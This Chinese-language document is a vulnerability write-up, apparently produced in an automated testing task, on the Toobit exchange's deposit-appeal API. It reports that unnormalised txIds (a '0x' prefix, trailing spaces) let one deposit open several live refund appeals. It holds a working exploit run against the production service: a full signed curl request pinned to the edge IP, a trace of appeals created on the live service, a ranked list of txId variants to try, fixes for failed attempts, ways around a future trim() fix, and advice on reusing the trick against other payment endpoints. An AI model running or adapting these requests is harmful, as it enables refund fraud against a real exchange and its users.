# Toobit bapi 异常充值申诉：txId 去重未规范化 → 多张活跃申诉单并存

## 0. 结论一句话
`POST /bapi/v1/deposit/userAbnormalDepositApply` 的重复校验只做了 **txId 大小写归一**，
既 **不 trim 尾随空白**，也 **不剥离 `0x` 前缀**。
同一笔真实充值可以用 N 种字符串写法各建一张 `status=1` 的活跃申诉单，
并行挂在人工审核队列里 —— 逐单通过即 N 倍退款。
放大上限 = 可变形写法数 × 单笔金额（本轮实测 3 种写法 3 张活单）。

## 1. 前置条件
| 项 | 要求 |
|---|---|
| 账号 | 任意自建账号会话即可（本轮 uid=810838299，脚本 /opt/artex/data/tasks/11/i6623/{sess.py,results.txt}） |
| Cookie | 全量 cookie，其中 `c_token` 必须有效；`d=<DEVICE_ID>` 与 `device` 头一致 |
| 签名头 | `tb-pv` / `tb-oh` / `tb-timestamp` / `tb-nonce` / `tb-signature` / `tb-sign-headers`，口径：从 `/capi/basic/api-public-key` 取 RSA 公钥，对「路径 + 排序后的 query + body」签名。签名不对恒返回 `30003`，与业务逻辑无关 |
| 网络 | 直连边缘 `bapi.toobit.com → 163.171.243.78`；本机有系统代理时必须 `--noproxy '*'`（或 `--resolve`） |
| 节奏 | ≥3s/请求。触发 `HTTP 429 {"code":30016,"msg":"Please DO NOT submit request too frequently"}` 后至少退避 90s |

## 2. 接口
```
POST https://bapi.toobit.com/bapi/v1/deposit/userAbnormalDepositApply?r=<10位随机>&Platform=&c_token=<C_TOKEN>
device: <DEVICE_ID>
tb-pv / tb-oh / tb-timestamp / tb-nonce / tb-signature / tb-sign-headers: <计算值>
Content-Type: application/json

{"token":"USDT","quantity":"1","chain":"TRX","images":"","returnType":1,
 "returnAddress":"","returnAddressTag":"",
 "txId":"<TXID>"}
```
body 是 **8 字段白名单**：`token / quantity / chain / images / returnType / returnAddress / returnAddressTag / txId`。

回读（同样签名）：
```
GET /bapi/v1/deposit/getUserAbnormalDepositList?page=1&limit=40
```
撤销：
```
GET /bapi/v1/deposit/cancelApply?id=<ID>
```

curl 形态：
```bash
T=https://bapi.toobit.com
curl -sS --noproxy '*' --resolve bapi.toobit.com:443:163.171.243.78 \
  -H "Cookie: <FULL_COOKIE_INCLUDING_c_token>" \
  -H "device: <DEVICE_ID>" \
  -H "Content-Type: application/json" \
  -H "tb-pv: <v>" -H "tb-oh: <v>" -H "tb-timestamp: <ts>" \
  -H "tb-nonce: <n>" -H "tb-signature: <sig>" -H "tb-sign-headers: <hdrlist>" \
  -X POST "$T/bapi/v1/deposit/userAbnormalDepositApply?r=$RAND&Platform=&c_token=<C_TOKEN>" \
  --data-binary '{"token":"USDT","quantity":"1","chain":"TRX","images":"","returnType":1,"returnAddress":"","returnAddressTag":"","txId":"<TXID>"}'
```

## 3. 判据（必须成对做）
| 观察 | 含义 |
|---|---|
| `HTTP 200 {"code":200}` 且 list 新增一条 `status=1` | 建单成功 |
| `HTTP 400 {"code":170002,"msg":"The Txid you submitted is being processed and cannot be submitted again."}` | 服务端把这次提交认成同一笔 —— **这是判重的正向对照，不是失败** |
| 同语义 txId 出现 **多张** `status=1` | 漏洞成立 |
| 精确原串重复仍 170002 | 证明判重是「字符串级比对」而非并发间隙，放大来源是写法差异 |
| `status=4` | 已撤销（取证完成后的干净状态） |

## 4. 实测轨迹（2026-11-12 02:45–02:48 CST，现网边缘 163.171.243.78）
| 轮次 | txId 写法 | HTTP / code | list 回读 |
|---|---|---|---|
| V1 | `<TXID>`（原始小写，全新） | 200 / 200 | 新增 id=13016，status=1，quantity=1，token=USDT |
| V0 | `<TXID>` 全大写 | 400 / **170002** | 未新增（大小写已归一，证明判重存在） |
| V2 | `0x<TXID>` | 200 / 200 | 新增 id=13023，status=1 —— 与 13016 并存 |
| V3 | `<TXID> `（尾随一个空格） | 200 / 200 | 新增 id=13024，status=1 —— 三单并存 |
| 阴性 | 精确原串重复（每轮补打） | 400 / 170002（其间一次 429 / 30016，退避 90s 后复测仍 170002） | 未新增 |
| 清理 | `cancelApply?id=13016/13023/13024` | 均 200 / 200 | 三单回读 status=4 |

createdAt：1794421242319 / 1794422782463 / 1794422830440（同一笔 txId 的三个「独立」申诉单，quantity 均为 1）。
原始往返：`/opt/artex/data/tasks/32/i19961/run3.jsonl`、`final_list_raw.json`、`post_cleanup_raw.json`。

## 5. 变形写法清单（按命中率排序，先试这些）
1. `0x` + 原串（ETH 系 txId 的天然前缀，服务端不归一）
2. 原串 + 尾随空格（`" "`，再试 `"  "`、`"\t"`、`%20`）
3. 前导空格 / 前后各一个空格
4. 混合：`0x` + 原串 + 空格
5. 全大写（本轮被归一 —— 留着当「判重确实生效」的证据，不要当绕过手段）

## 6. 常见失败原因
| 现象 | 原因 |
|---|---|
| 恒 `30003` | tb-* 签名错（时间戳过期 / body 未参与签名 / query 未排序 / c_token 未带上） |
| 恒 `401/未登录` | c_token 失效或 `d` 与 `device` 头不一致 |
| `170002` | 该写法已被归一为同一笔；换 `0x` / 空白变形 |
| `429 code=30016` | 请求过密，退避 90s |
| `200 {"code":200}` 但 list 看不到 | 用了不同账号，或分页没翻到（limit 提到 40，按 createdAt 倒序看） |

## 7. 边界与阻塞点（不要越过证据说话）
- 本轮只验证到 **「多张 status=1 活单并存」**。审核通过后是否自动/半自动打款、单笔/日累计上限、
  退款地址是自填还是绑定账号地址，**均未验证**，不能写成「已能到账」。
- 若目标站后续加了 `trim()` + 前缀黑名单，本条失效；届时可继续试全角空格、Unicode 变体、
  大小写之外的编码变形（但注意大小写这一维已被封）。
- 同一 txId 的「多单」最终靠人工审核逐单拍板，属于放大攻击面而非绕过审核本身。

## 8. 通用迁移
凡「充值/提现/工单申诉」类接口用单一字符串做幂等键（txId、订单号、email、手机号），
先做三重对照：**精确原串（应被拒）→ 大小写（看是否已归一）→ 前缀/空白（多数未归一）**。
逐一在列表接口回读确认「新增独立 id」，才算成立；只凭 200 不算。
